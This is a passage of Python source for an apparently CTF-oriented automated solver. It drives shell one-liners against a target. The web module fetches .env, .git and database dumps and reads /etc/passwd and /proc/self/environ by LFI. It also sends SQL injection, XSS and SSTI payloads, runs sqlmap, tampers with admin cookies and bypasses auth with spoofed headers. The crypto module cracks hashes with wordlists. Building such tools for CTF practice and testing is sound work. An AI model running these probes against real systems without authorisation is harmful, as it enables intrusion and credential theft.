                score = hyp.value * (1.0 + spec.weight / 10.0) + (0.2 if self.artifacts.count() else 0.0)
                rows.append(Plan(spec, hyp.id, hyp.title, score))
        rows.sort(key=lambda p: -p.score)
        return rows[:limit]

    def mark_running(self, plan):
        self.running.add(plan.spec.id)

    def mark_done(self, plan, ok):
        self.running.discard(plan.spec.id)
        self.executed += 1
        (self.done if ok else self.failed).add(plan.spec.id)


def limit_child(mem_mb):
    def apply():
        try:
            resource.setrlimit(resource.RLIMIT_AS, (mem_mb << 20, mem_mb << 20))
        except Exception:
            pass
        try:
            os.setsid()
        except Exception:
            pass
    return apply


def env_key(key):
    return re.sub(r"[^A-Za-z0-9_]", "_", key).upper()


class Executor:
    def __init__(self, run_dir, artifacts, flags, intel, providers, extra=None, mem_mb=2048, tls_verify=False):
        self.run_dir = run_dir
        self.artifacts = artifacts
        self.flags = flags
        self.intel = intel
        self.providers = providers
        self.extra = extra or {}
        self.mem_mb = mem_mb
        self.tls_verify = tls_verify

    def env(self, op_dir):
        env = dict(os.environ)
        env.update({
            "LC_ALL": "C", "T": self.intel.raw, "U": self.intel.url or self.intel.raw,
            "H": self.intel.host, "P": str(self.intel.port or ""), "S": self.intel.scheme,
            "R": self.intel.root, "D": self.intel.host, "PTH": self.intel.path,
            "KIND": self.intel.kind, "FMT": ",".join(self.flags.known()),
            "FMTRE": self.flags.grep(), "THRESHOLD": str(self.flags.threshold),
            "DIR": op_dir, "ART": ensure_dir(os.path.join(op_dir, "art")),
            "LOG": os.path.join(op_dir, "evidence.log"), "TMP": ensure_dir(os.path.join(op_dir, "tmp")),
            "OUT": os.path.join(op_dir, "hits.txt"), "WD": self.run_dir, "OUTDIR": self.run_dir,
            "CK": self.extra.get("cookie", ""), "A": self.extra.get("auth", ""),
            "PROXY": self.extra.get("proxy", ""), "INSECURE": "" if self.tls_verify else "-k",
        })
        for key, val in self.extra.items():
            env[env_key(key)] = str(val)
        return env

    def execute(self, spec, hyp_id="", attempt=1):
        exec_id = "%s-%d-%d" % (spec.id.split(".")[0], int(time.time() * 1000) % 100000, attempt)
        op_dir = os.path.join(self.run_dir, "ops", "%s_%s" % (exec_id, spec.id.replace(".", "_")))
        ensure_dir(op_dir)
        res = OpResult(spec.id, spec.capability, spec.name, OpStatus.ERROR, exec_id=exec_id,
                       attempt=attempt, hypothesis=hyp_id)
        started = time.time()
        proc = None
        out = b""
        err = b""
        try:
            proc = subprocess.Popen(["bash", "-lc", SELF + spec.body], cwd=self.run_dir, env=self.env(op_dir),
                                    stdout=subprocess.PIPE, stderr=subprocess.PIPE,
                                    preexec_fn=limit_child(self.mem_mb), start_new_session=True)
            out, err = proc.communicate(timeout=spec.timeout * (2 if attempt > 1 else 1))
            res.exit = proc.returncode
        except subprocess.TimeoutExpired:
            if proc:
                try:
                    os.killpg(proc.pid, 15)
                    proc.communicate(timeout=8)
                except Exception:
                    try:
                        os.killpg(proc.pid, 9)
                    except Exception:
                        pass
            res.exit = 124
            err = b"TIMEOUT"
        except Exception as exc:
            res.exit = 1
            err = str(exc).encode()
        res.elapsed = round(time.time() - started, 3)
        res.ended = now()
        with open(os.path.join(op_dir, "shell.log"), "wb") as f:
            f.write(out or b"")
            if err:
                f.write(b"\n### STDERR\n" + err)
        res.evidence_bytes = len(out or b"")
        self._harvest(op_dir, res)
        if res.candidates:
            res.status = OpStatus.OK
        elif res.exit == 124:
            res.status = OpStatus.TIMEOUT
        elif res.exit != 0 and res.evidence_bytes == 0:
            res.status = OpStatus.ERROR
        else:
            res.status = OpStatus.NO_EVIDENCE
        if res.exit:
            res.reason = "exit %d" % res.exit
        if res.status in (OpStatus.ERROR, OpStatus.TIMEOUT) and attempt <= spec.retry:
            return self.execute(spec, hyp_id, attempt + 1)
        return res

    def _harvest(self, op_dir, res):
        for name in ("hits.txt", "evidence.log", "shell.log"):
            path = os.path.join(op_dir, name)
            if not os.path.exists(path):
                continue
            for cand in self.flags.harvest(read_text(path, 4 << 20), res.op_id, None, name):
                if cand.value not in res.candidates:
                    res.candidates.append(cand.value)
        art_dir = os.path.join(op_dir, "art")
        if not os.path.isdir(art_dir):
            return
        for art in self.artifacts.register_dir(art_dir, res.op_id):
            res.artifacts.append(art.id)
            if art.size < (8 << 20):
                for cand in self.flags.harvest_bytes(read_bytes(art.path, 4 << 20), res.op_id, art.id):
                    if cand.value not in res.candidates:
                        res.candidates.append(cand.value)


CANONICAL = ("/flag.txt", "/flag", "/robots.txt", "/.env", "/flag.php")


class Validator:
    def __init__(self, intel, flags, submit_url="", submit_field="flag"):
        self.intel = intel
        self.flags = flags
        self.submit_url = submit_url
        self.submit_field = submit_field

    def sources(self):
        out = []
        if self.intel.exists and os.path.isfile(self.intel.path):
            out.append(self.intel.path)
        if self.intel.root:
            out.extend(join(self.intel.root, p) for p in CANONICAL)
        return out

    def verify(self, cand):
        if cand.state == CandState.VALIDATED:
            return True
        for src in self.sources():
            body = sh(["curl", "-sk", "-m", "12", src], 18)[1] if src.startswith("http") else read_text(src, 2 << 20)
            if body and cand.value.lower() in body.lower():
                self.flags.set_state(cand, CandState.VALIDATED, "reread " + src)
                return True
        if self.submit_url and self._submit(cand):
            return True
        self.flags.set_state(cand, CandState.INCONCLUSIVE, "no authoritative source")
        return False

    def _submit(self, cand):
        rc, out, _ = sh(["curl", "-sk", "-m", "20", "-X", "POST", "-d",
                         "%s=%s" % (self.submit_field, cand.value), self.submit_url], 30)
        body = (out or "").lower()
        for token in ("correct", "accepted", "congrat", "solved", "good job"):
            if token in body:
                self.flags.set_state(cand, CandState.VALIDATED, "platform accepted")
                return True
        if re.search(r"incorrect|wrong|invalid|nope", body):
            self.flags.set_state(cand, CandState.REJECTED, "platform rejected")
        return False


class Report:
    def __init__(self, run_dir, intel, flags, artifacts, hypotheses, results, trace, providers, started):
        self.run_dir = run_dir
        self.intel = intel
        self.flags = flags
        self.artifacts = artifacts
        self.hypotheses = hypotheses
        self.results = results
        self.trace = trace
        self.providers = providers
        self.started = started

    def outcome(self):
        if self.flags.validated():
            return "SOLVED_VALIDATED"
        if self.flags.ranked():
            return "CANDIDATE_UNVERIFIED"
        return "UNSOLVED" if self.results else "NO_EXECUTION"

    def unresolved(self):
        out = ["%s: %s %s" % (r.op_id, r.status.value, r.reason).strip()
               for r in self.results if r.status.value in ("MISSING_PROVIDER", "TIMEOUT", "ERROR", "SKIPPED", "MISMATCH")]
        out.extend("open hypothesis: " + h.title for h in self.hypotheses.open_items())
        return out

    def payload(self):
        counts = {}
        for r in self.results:
            counts[r.status.value] = counts.get(r.status.value, 0) + 1
        return {"schema": 1, "generated": now(), "started": self.started, "target": self.intel.raw,
                "classification": self.intel.as_dict(), "outcome": self.outcome(),
                "flag_formats": self.flags.formats, "inferred_formats": self.flags.inferred,
                "candidates": [c.as_dict() for c in self.flags.ranked(True)],
                "rejected_reasons": self.flags.rejected, "hypotheses": self.hypotheses.as_list(),
                "operations": [r.as_dict() for r in self.results], "status_counts": counts,
                "plan": self.trace, "artifacts": [a.as_dict() for a in self.artifacts.all()],
                "providers": self.providers, "unresolved": self.unresolved()}

    def write(self):
        jpath = os.path.join(self.run_dir, "report.json")
        mpath = os.path.join(self.run_dir, "report.md")
        write_json(jpath, self.payload())
        with open(mpath, "w", encoding="utf-8") as f:
            f.write("# CTF report\n\n- target: `%s`\n- kind: %s (%d)\n- outcome: **%s**\n\n## candidates\n\n"
                    % (self.intel.raw, self.intel.kind, self.intel.confidence, self.outcome()))
            for c in self.flags.ranked(True):
                f.write("- `%s` state=%s score=%d sources=%s\n" % (c.value, c.state.value, c.score, ",".join(c.evidence[:3])))
            f.write("\n## operations\n\n")
            for r in self.results:
                f.write("- %s `%s` evidence=%d %s\n" % (r.status.value, r.op_id, r.evidence_bytes, r.reason))
            f.write("\n## artifacts\n\n")
            for a in self.artifacts.all():
                f.write("- %s %s %d %s\n" % (a.id, a.role, a.size, a.path))
            f.write("\n## unresolved\n\n")
            for item in self.unresolved():
                f.write("- %s\n" % item)
        return jpath, mpath


class Builder:
    def __init__(self, cap_id, short):
        self.cap_id = cap_id
        self.short = short
        self.ops = []

    def add(self, name, body, kinds=("any",), requires=(), consumes=(), produces=(), timeout=180,
            network=False, locations=(), weight=1, description="", retry=1):
        spec = OpSpec("%s.%s" % (self.short, slug(name)), name, self.cap_id, body, tuple(kinds),
                      tuple(tuple(g) for g in requires), tuple(consumes), tuple(produces),
                      timeout, network, tuple(locations), weight, description, retry)
        self.ops.append(spec)
        return spec

    def cap(self, label, summary, kinds, locations=(), network=False):
        return Capability(self.cap_id, label, summary, tuple(kinds), self.ops, tuple(locations), network)


def build_web():
    b = Builder("ctf.web-flag-hunt", "web")
    b.add("Robots Sweep", "for p in /robots.txt /sitemap.xml /security.txt /.well-known/security.txt /humans.txt /manifest.json; do echo \"### $p\" >> \"$LOG\"; $C -w '\\n%{http_code}\\n' \"$R$p\" >> \"$LOG\" 2>&1; done", ("web",), network=True, locations=["/robots.txt", "/sitemap.xml", "/security.txt"])
    b.add("Sitemap Sweep", "$C \"$R/sitemap.xml\" > \"$TMP/s\" 2>&1; grep -Eo 'https?://[^<>\" ]+' \"$TMP/s\" | sort -u | head -60 > \"$TMP/l\"; while read -r u; do $C \"$u\" >> \"$LOG\" 2>&1; done < \"$TMP/l\"", ("web",), timeout=300, network=True, locations=["sitemap children"], produces=("pages",))
    b.add("Security Txt", "for p in /.well-known/security.txt /security.txt /.well-known/openid-configuration; do $C \"$R$p\" >> \"$LOG\" 2>&1; done", ("web",), network=True, locations=["security.txt"])
    b.add("Source Comments", "$C \"$U\" > \"$TMP/pg\" 2>&1; grep -Eo '<!--[^>]*-->' \"$TMP/pg\" >> \"$LOG\" 2>&1; grep -Eio 'type=\"hidden\"[^>]*' \"$TMP/pg\" >> \"$LOG\" 2>&1; grep -Eio '(todo|fixme|flag)[^<]{0,120}' \"$TMP/pg\" >> \"$LOG\" 2>&1", ("web",), network=True, locations=["comments", "hidden inputs"], produces=("page",))
    b.add("Hidden Fields", "$C \"$U\" > \"$TMP/pg\" 2>&1; grep -Eio 'name=\"[^\"]+\" value=\"[^\"]*\"' \"$TMP/pg\" >> \"$LOG\" 2>&1; grep -Eio 'data-[a-z-]+=\"[^\"]*\"' \"$TMP/pg\" >> \"$LOG\" 2>&1", ("web",), network=True, locations=["input values"])
    b.add("Header Flags", "$C -D \"$TMP/hd\" -o /dev/null \"$U\" 2>&1; cat \"$TMP/hd\" >> \"$LOG\"; $C -I \"$U\" >> \"$LOG\" 2>&1", ("web",), network=True, locations=["headers", "cookies"])
    b.add("Cookie Flags", "$C -D \"$TMP/hd\" -o /dev/null \"$U\" 2>&1; cat \"$TMP/hd\" >> \"$LOG\"; for v in admin=true role=admin is_admin=1 debug=1 flag=1; do $C -H \"Cookie: ${CK:-x=1}; $v\" \"$U\" >> \"$LOG\" 2>&1; done", ("web",), network=True, locations=["cookie tamper"])
    b.add("Script Sweep", "$C \"$U\" > \"$TMP/pg\" 2>&1; grep -Eo '(src|href)=\"[^\"]+\"' \"$TMP/pg\" | sed 's/^[^=]*=\"//;s/\"$//' | sort -u > \"$TMP/l\"; while read -r p; do case \"$p\" in http*) u=\"$p\";; /*) u=\"$R$p\";; *) u=\"$R/$p\";; esac; $C \"$u\" >> \"$LOG\" 2>&1; done < \"$TMP/l\"", ("web",), timeout=300, network=True, locations=["linked scripts"], produces=("js",))
    b.add("Source Map", "$C \"$U\" > \"$TMP/pg\" 2>&1; grep -Eo '[^\"]+\\.js' \"$TMP/pg\" | sort -u | head -30 > \"$TMP/l\"; while read -r p; do case \"$p\" in http*) u=\"$p\";; /*) u=\"$R$p\";; *) u=\"$R/$p\";; esac; for s in \"$u\" \"$u.map\"; do $C \"$s\" >> \"$LOG\" 2>&1; done; done < \"$TMP/l\"", ("web",), timeout=300, network=True, locations=["sourcemaps"])
    b.add("Backup Files", "for p in /index.php.bak /index.php~ /app.py.bak /source.zip /backup.zip /db.sql /.svn/entries /composer.lock; do echo \"$($C -o /dev/null -w '%{http_code}' \"$R$p\") $p\" >> \"$LOG\"; done; for p in /index.php.bak /.env.bak /backup.zip /db.sql; do $C \"$R$p\" >> \"$LOG\" 2>&1; done", ("web",), timeout=300, network=True, locations=["bak", "archives", "sql"], produces=("dump",))
    b.add("Git Leak", "mkdir -p \"$ART/git\"; for p in /.git/HEAD /.git/config /.git/logs/HEAD /.git/index /.git/COMMIT_EDITMSG /.git/packed-refs; do echo \"$($C -o /dev/null -w '%{http_code}' \"$R$p\") $p\" >> \"$LOG\"; $C \"$R$p\" >> \"$LOG\" 2>&1; done; if have git-dumper; then timeout 180 git-dumper \"$R/.git\" \"$ART/git\" >> \"$LOG\" 2>&1; fi", ("web",), timeout=420, network=True, locations=[".git/HEAD", ".git/config", "git-dumper"], produces=("gitdump",))
    b.add("Env Leak", "for p in /.env /.env.bak /.env.local /.env.production /config.php.bak /wp-config.php.bak /docker-compose.yml /package.json; do $C \"$R$p\" >> \"$LOG\" 2>&1; done", ("web",), timeout=300, network=True, locations=[".env", "config"])
    b.add("Db Leak", "mkdir -p \"$ART/db\"; for p in /db.sql /dump.sql /backup.sql /data.sql /database.sqlite /.sqlite /app.db; do $C -o \"$ART/db/$(basename $p)\" \"$R$p\" >> \"$LOG\" 2>&1; done", ("web",), timeout=300, network=True, locations=["sql dumps"], produces=("dump",))
    b.add("Param Fuzz", "for k in \"${PARAM:-id}\" id file page path cmd debug test name q view include url; do $C \"$U?$k=flag\" >> \"$LOG\" 2>&1; $C \"$U?$k=../../../../etc/passwd\" >> \"$LOG\" 2>&1; done", ("web",), timeout=420, network=True, locations=["flag value", "traversal value"])
    b.add("Lfi Read", "for k in file page path view include doc template lang load src; do for v in /flag /flag.txt ../../../../flag.txt ../../../../etc/passwd php://filter/convert.base64-encode/resource=index.php /proc/self/environ; do $C \"$U?$k=$v\" >> \"$LOG\" 2>&1; done; done", ("web",), timeout=420, network=True, locations=["/flag", "/etc/passwd", "php filter"])
    b.add("Sqli Probe", "for v in \"'\" \"1' or '1'='1\" \"1 union select 1,2,3-- -\" \"1' and extractvalue(1,concat(0x7e,version()))-- -\"; do $C -G --data-urlencode \"id=$v\" \"$U\" >> \"$LOG\" 2>&1; done; if have sqlmap; then timeout 240 sqlmap -u \"$U?id=1\" --batch --level 2 --risk 1 --parse-errors >> \"$LOG\" 2>&1; fi", ("web",), timeout=420, network=True, locations=["sql errors", "union", "sqlmap"])
    b.add("Xss Probe", "for k in q s search name; do for v in '<script>alert(1)</script>' '<img src=x onerror=alert(1)>' '{{7*7}}'; do $C -G --data-urlencode \"$k=$v\" \"$U\" >> \"$LOG\" 2>&1; done; done", ("web",), timeout=300, network=True, locations=["reflection", "ssti probe"])
    b.add("Auth Bypass", "for p in /admin /dashboard /internal /flag /admin/flag; do $C \"$R$p\" >> \"$LOG\" 2>&1; $C -H 'X-Forwarded-For: 127.0.0.1' -H \"X-Original-URL: $p\" \"$U\" >> \"$LOG\" 2>&1; done", ("web",), timeout=420, network=True, locations=["admin", "X-Original-URL"])
    b.add("Api Sweep", "for p in /api /api/v1 /api/flag /api/user /api/health /swagger.json /openapi.json /graphql; do echo \"$($C -o /dev/null -w '%{http_code}' \"$R$p\") $p\" >> \"$LOG\"; $C \"$R$p\" >> \"$LOG\" 2>&1; done", ("web",), timeout=300, network=True, locations=["api", "swagger", "graphql"], produces=("api",))
    b.add("Graphql Probe", "for p in /graphql /api/graphql /query; do $C -H 'Content-Type: application/json' -d '{\"query\":\"{__schema{types{name}}}\"}' \"$R$p\" >> \"$LOG\" 2>&1; $C -H 'Content-Type: application/json' -d '{\"query\":\"{flag}\"}' \"$R$p\" >> \"$LOG\" 2>&1; done", ("web",), timeout=300, network=True, locations=["introspection"])
    b.add("Cors Probe", "for o in 'https://evil.test' 'null' \"$R\"; do $C -D - -o /dev/null -H \"Origin: $o\" \"$U\" >> \"$LOG\" 2>&1; done", ("web",), network=True, locations=["origin reflection"])
    b.add("Ssti Probe", "for v in '{{7*7}}' '${7*7}' '#{7*7}' '<%= 7*7 %>' '{{config}}'; do $C -G --data-urlencode \"name=$v\" \"$U\" >> \"$LOG\" 2>&1; done", ("web",), timeout=300, network=True, locations=["jinja", "freemarker", "erb"])
    b.add("Dir Brute", "W=/usr/share/seclists/Discovery/Web-Content/common.txt; if have feroxbuster; then timeout 300 feroxbuster -u \"$R\" -w \"$W\" -d 1 -q >> \"$LOG\" 2>&1; elif have gobuster; then timeout 300 gobuster dir -u \"$R\" -w \"$W\" -q >> \"$LOG\" 2>&1; elif have ffuf; then timeout 300 ffuf -u \"$R/FUZZ\" -w \"$W\" -s >> \"$LOG\" 2>&1; else for p in /flag /flag.txt /admin /backup /debug /api; do echo \"$($C -o /dev/null -w '%{http_code}' \"$R$p\") $p\" >> \"$LOG\"; done; fi", ("web",), timeout=420, network=True, locations=["wordlist dirs"], requires=(("feroxbuster", "gobuster", "ffuf", "curl"),))
    b.add("Admin Sweep", "for p in /admin /administrator /manager/html /console /server-status /actuator /actuator/env /metrics; do echo \"$($C -o /dev/null -w '%{http_code}' \"$R$p\") $p\" >> \"$LOG\"; $C \"$R$p\" >> \"$LOG\" 2>&1; done", ("web",), timeout=300, network=True, locations=["admin", "actuator"])
    b.add("Phpinfo Sweep", "for p in /phpinfo.php /info.php /test.php /server-info; do $C \"$R$p\" >> \"$LOG\" 2>&1; done", ("web",), timeout=240, network=True, locations=["phpinfo"])
    b.add("Tech Finger", "if have whatweb; then timeout 90 whatweb -a 1 \"$U\" >> \"$LOG\" 2>&1; fi; $C -D - -o /dev/null \"$U\" >> \"$LOG\" 2>&1; $C \"$R/package.json\" >> \"$LOG\" 2>&1", ("web",), timeout=240, network=True, locations=["whatweb", "headers"])
    b.add("Host Header", "for v in localhost 127.0.0.1 \"$H\"; do $C -H \"Host: $v\" -H \"X-Forwarded-Host: $v\" \"$U\" >> \"$LOG\" 2>&1; done", ("web",), network=True, locations=["host header"])
    b.add("Upload Probe", "for p in /upload /uploads /files /upload.php /api/upload; do echo \"$($C -o /dev/null -w '%{http_code}' \"$R$p\") $p\" >> \"$LOG\"; done", ("web",), timeout=240, network=True, locations=["upload dirs"])
    return b.cap("WEB FLAG HUNT", "Traverse web flag locations across source headers scripts backups git env db params lfi sqli xss api", ("web", "host"), ["/robots.txt", "/.env", "/.git/HEAD", "/flag.txt", "/admin", "/api", "/debug"], True)


def build_crypto():
    b = Builder("ctf.crypto-flag-hunt", "crypto")
    b.add("Auto Decode", "S=\"${CIPHERTEXT:-}\"; [ -z \"$S\" ] && [ -f \"$PTH\" ] && S=$(head -c 8000 \"$PTH\"); python3 -c 'import base64,binascii,codecs,sys,urllib.parse\ns=sys.argv[1]\nfor i in range(1,6):\n try: s=base64.b64decode(s+\"=\"*(-len(s)%4)).decode(\"utf-8\",\"ignore\"); print(\"b64\",i,s[:2000])\n except Exception: break\nfor f,t in ((binascii.unhexlify,\"hex\"),(codecs.decode,\"rot13\")):\n try: print(t,(f(s,\"rot13\") if t==\"rot13\" else f(s)).decode(\"utf-8\",\"ignore\")[:1500])\n except Exception: pass\nprint(\"url\",urllib.parse.unquote_plus(s)[:1500])' \"$S\" >> \"$LOG\" 2>&1", ("text", "file", "unknown"), locations=["base64", "hex", "rot13", "url"])
    b.add("Base Chain", "S=\"${CIPHERTEXT:-}\"; for i in $(seq 1 6); do S=$(printf '%s' \"$S\" | base64 -d 2>/dev/null) || break; printf '%s\\n' \"$S\" >> \"$LOG\"; done", ("text",), locations=["nested base64"])
    b.add("Base32 Decode", "S=\"${CIPHERTEXT:-}\"; [ -z \"$S\" ] && [ -f \"$PTH\" ] && S=$(head -c 4000 \"$PTH\"); printf '%s' \"$S\" | base32 -d >> \"$LOG\" 2>&1", ("text",), locations=["base32"])
    b.add("Base58 Decode", "python3 -c 'import sys\nA=\"123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz\"\nn=0\nfor c in sys.argv[1].strip(): n=n*58+A.index(c)\nprint(n.to_bytes((n.bit_length()+7)//8,\"big\").decode(\"utf-8\",\"ignore\"))' \"${CIPHERTEXT:-}\" >> \"$LOG\" 2>&1", ("text",), locations=["base58"])
    b.add("Base85 Decode", "python3 -c 'import base64,sys\nfor f in (base64.b85decode,base64.a85decode):\n try: print(f(sys.argv[1].strip()).decode(\"utf-8\",\"ignore\"))\n except Exception: pass' \"${CIPHERTEXT:-}\" >> \"$LOG\" 2>&1", ("text",), locations=["base85"])
    b.add("Hex Decode", "S=\"${CIPHERTEXT:-}\"; [ -z \"$S\" ] && [ -f \"$PTH\" ] && S=$(head -c 8000 \"$PTH\"); printf '%s' \"$S\" | sed 's/0x//g;s/ //g;s/://g' | xxd -r -p >> \"$LOG\" 2>&1", ("text",), locations=["hex"])
    b.add("Binary Decode", "python3 -c 'import sys,re\ns=re.sub(r\"[^01]\",\"\",sys.argv[1])\nprint(\"\".join(chr(int(s[i:i+8],2)) for i in range(0,len(s)-7,8)))' \"${CIPHERTEXT:-}\" >> \"$LOG\" 2>&1", ("text",), locations=["binary"])
    b.add("Decimal Decode", "python3 -c 'import sys,re\nprint(\"\".join(chr(x) for x in (int(v) for v in re.findall(r\"\\d+\",sys.argv[1])) if 9<x<127))' \"${CIPHERTEXT:-}\" >> \"$LOG\" 2>&1", ("text",), locations=["decimal"])
    b.add("Octal Decode", "python3 -c 'import sys,re\nprint(\"\".join(chr(int(v,8)) for v in re.findall(r\"[0-7]{2,3}\",sys.argv[1])))' \"${CIPHERTEXT:-}\" >> \"$LOG\" 2>&1", ("text",), locations=["octal"])
    b.add("Url Decode", "python3 -c 'import urllib.parse,sys\ns=sys.argv[1]\nfor _ in range(3): s=urllib.parse.unquote_plus(s)\nprint(s)' \"${CIPHERTEXT:-}\" >> \"$LOG\" 2>&1", ("text",), locations=["percent"])
    b.add("Rot Brute", "S=\"${CIPHERTEXT:-}\"; [ -z \"$S\" ] && [ -f \"$PTH\" ] && S=$(head -c 4000 \"$PTH\"); python3 -c 'import sys\ns=sys.argv[1]\nfor i in range(1,26): print(i,\"\".join(chr((ord(c)-97-i)%26+97) if c.islower() else chr((ord(c)-65-i)%26+65) if c.isupper() else c for c in s))' \"$S\" >> \"$LOG\" 2>&1", ("text",), locations=["rot1-25"])
    b.add("Caesar Brute", "S=\"${CIPHERTEXT:-}\"; for i in $(seq 1 25); do printf '%s' \"$S\" | tr 'A-Za-z' \"$(printf %s {A..Z} | cut -c$((i+1))-26)$(printf %s {A..Z} | cut -c1-$i)$(printf %s {a..z} | cut -c$((i+1))-26)$(printf %s {a..z} | cut -c1-$i)\" >> \"$LOG\"; echo >> \"$LOG\"; done", ("text",), locations=["caesar"])
    b.add("Atbash Decode", "printf '%s' \"${CIPHERTEXT:-}\" | tr 'A-Za-z' 'ZYXWVUTSRQPONMLKJIHGFEDCBAzyxwvutsrqponmlkjihgfedcba' >> \"$LOG\" 2>&1", ("text",), locations=["atbash"])
    b.add("Xor Brute", "[ -f \"$PTH\" ] && python3 -c 'import sys\nb=open(sys.argv[1],\"rb\").read()[:20000]\nfor k in range(1,256):\n o=bytes(x^k for x in b)\n if b\"flag\" in o.lower() or b\"{\" in o: print(k,o[:300].decode(\"latin1\",\"ignore\"))' \"$PTH\" >> \"$LOG\" 2>&1", ("file", "text"), timeout=300, locations=["single byte xor"])
    b.add("Vigenere Decode", "python3 -c 'import sys\ns=sys.argv[1];k=sys.argv[2]\nif not k: raise SystemExit\nr=[];j=0\nfor c in s:\n if c.isalpha():\n  b=97 if c.islower() else 65;r.append(chr((ord(c)-b-(ord(k[j%len(k)].lower())-97))%26+b));j+=1\n else: r.append(c)\nprint(\"\".join(r))' \"${CIPHERTEXT:-}\" \"${KEY:-}\" >> \"$LOG\" 2>&1", ("text",), locations=["vigenere"])
    b.add("Rail Fence", "python3 -c 'import sys\ns=sys.argv[1]\nfor r in range(2,9):\n rows=[\"\"]*r;i=0;d=1\n for c in s:\n  rows[i]+=c;i+=d\n  if i in (0,r-1): d=-d\n print(r,\"\".join(rows))' \"${CIPHERTEXT:-}\" >> \"$LOG\" 2>&1", ("text",), locations=["rail fence"])
    b.add("Affine Brute", "python3 -c 'import sys\ns=sys.argv[1]\nfor a in (1,3,5,7,9,11,15,17,19,21,23,25):\n inv=pow(a,-1,26)\n for b in range(26): print(a,b,\"\".join(chr((inv*((ord(c.lower())-97)-b))%26+97) if c.isalpha() else c for c in s))' \"${CIPHERTEXT:-}\" >> \"$LOG\" 2>&1", ("text",), timeout=240, locations=["affine"])
    b.add("Substitution Score", "python3 -c 'import sys,collections\nprint(collections.Counter(c.lower() for c in sys.argv[1] if c.isalpha()).most_common(15))' \"${CIPHERTEXT:-}\" >> \"$LOG\" 2>&1", ("text",), locations=["frequency"])
    b.add("Jwt Decode", "python3 -c 'import base64,sys\nfor p in sys.argv[1].strip().split(\".\")[:2]:\n p+=\"=\"*(-len(p)%4)\n try: print(base64.urlsafe_b64decode(p).decode(\"utf-8\",\"ignore\"))\n except Exception as e: print(e)' \"${CIPHERTEXT:-}\" >> \"$LOG\" 2>&1", ("text",), locations=["jwt header", "jwt payload"])
    b.add("Hash Identify", "echo \"${CIPHERTEXT:-}\" >> \"$LOG\"; have hashid && hashid \"${CIPHERTEXT:-}\" >> \"$LOG\" 2>&1; python3 -c 'import sys,re\ns=sys.argv[1].strip()\nfor p,n in ((r\"[a-f0-9]{32}\",\"md5\"),(r\"[a-f0-9]{40}\",\"sha1\"),(r\"[a-f0-9]{64}\",\"sha256\"),(r\"\\$2[aby]?\\$\",\"bcrypt\")):\n if re.fullmatch(p,s): print(n)' \"${CIPHERTEXT:-}\" >> \"$LOG\" 2>&1", ("text",), locations=["hash id"])
    b.add("Hash Crack", "echo \"${CIPHERTEXT:-}\" > \"$TMP/h\"; W=\"${WORDLIST:-/usr/share/wordlists/rockyou.txt}\"; have hashcat && timeout 500 hashcat -m 0 -a 0 \"$TMP/h\" \"$W\" --quiet --force --potfile-disable >> \"$LOG\" 2>&1; have john && timeout 500 john --wordlist=\"$W\" \"$TMP/h\" >> \"$LOG\" 2>&1", ("text",), timeout=600, requires=(("hashcat", "john"),), locations=["wordlist"])
    b.add("Rsa Check", "python3 -c 'import os,re,sys\np=sys.argv[1]\ns=open(p,\"rb\").read().decode(\"latin1\") if os.path.isfile(p) else \"\"\nprint(s[:1500])\nv={k:int(x) for k,x in re.findall(r\"\\b(n|e|c|p|q)\\s*=\\s*(\\d+)\",s)}\nprint(\"params\",sorted(v))\nif \"n\" in v and \"e\" in v:\n print(\"bits\",v[\"n\"].bit_length(),\"e\",v[\"e\"])\n if v[\"e\"]<65537: print(\"SMALL E\")\n if \"p\" in v and \"q\" in v: print(\"d\",pow(v[\"e\"],-1,(v[\"p\"]-1)*(v[\"q\"]-1)))' \"${PTH:-/dev/null}\" >> \"$LOG\" 2>&1", ("text", "file"), locations=["rsa params"])
    b.add("Aes Check", "file \"$PTH\" >> \"$LOG\" 2>&1; xxd \"$PTH\" | head -n 10 >> \"$LOG\" 2>&1; [ -n \"${KEY:-}\" ] && for m in aes-128-cbc aes-256-cbc aes-128-ecb; do printf '%s' \"${CIPHERTEXT:-}\" | openssl enc -$m -d -K \"$KEY\" -nopad >> \"$LOG\" 2>&1; done", ("file",), locations=["aes header", "decrypt"])
    b.add("Ecc Check", "grep -Eai 'curve|secp|P-256|G =|d =|prime' \"$PTH\" >> \"$LOG\" 2>&1; cat \"$PTH\" >> \"$LOG\" 2>&1", ("text", "file"), locations=["curve params"])
    b.add("Otp Reuse", "python3 -c 'import sys\nl=[x.strip() for x in open(sys.argv[1]) if x.strip()]\nif len(l)>1:\n a,b=bytes.fromhex(l[0]),bytes.fromhex(l[1])\n print(bytes(x^y for x,y in zip(a,b))[:400])' \"$PTH\" >> \"$LOG\" 2>&1", ("text",), locations=["ciphertext xor"])
    return b.cap("CRYPTO FLAG HUNT", "Decode and attack encodings ciphers hashes and key material", ("text", "file", "unknown"), ["base64", "hex", "rot13", "jwt payload", "rsa params", "hash wordlist", "aes key"])


def build_forensics():
    b = Builder("ctf.forensics-flag-hunt", "forensics")
    b.add("File Identify", "file \"$PTH\" >> \"$LOG\" 2>&1; stat \"$PTH\" >> \"$LOG\" 2>&1; md5sum \"$PTH\" >> \"$LOG\" 2>&1", ("file", "binary", "archive"), locations=["file type", "stat"])
    b.add("Strings Sweep", "strings -n 4 \"$PTH\" >> \"$LOG\" 2>&1; strings -el \"$PTH\" >> \"$LOG\" 2>&1", ("file", "binary"), timeout=300, locations=["strings"])
    b.add("Metadata Sweep", "have exiftool && exiftool -a -G1 \"$PTH\" >> \"$LOG\" 2>&1; have mediainfo && mediainfo \"$PTH\" >> \"$LOG\" 2>&1", ("file", "image", "audio"), locations=["exif", "mediainfo"])
    b.add("Binwalk Sweep", "mkdir -p \"$ART/bw\"; have binwalk && timeout 300 binwalk -eM -C \"$ART/bw\" \"$PTH\" >> \"$LOG\" 2>&1", ("file", "firmware", "image"), timeout=420, requires=(("binwalk",),), locations=["embedded offsets"], produces=("extracted",))
    b.add("Archive Sweep", "mkdir -p \"$ART/ar\"; 7z x -y -o\"$ART/ar\" \"$PTH\" >> \"$LOG\" 2>&1; unzip -o \"$PTH\" -d \"$ART/ar\" >> \"$LOG\" 2>&1; tar -xf \"$PTH\" -C \"$ART/ar\" >> \"$LOG\" 2>&1", ("archive",), timeout=420, locations=["extracted tree"], produces=("extracted",))
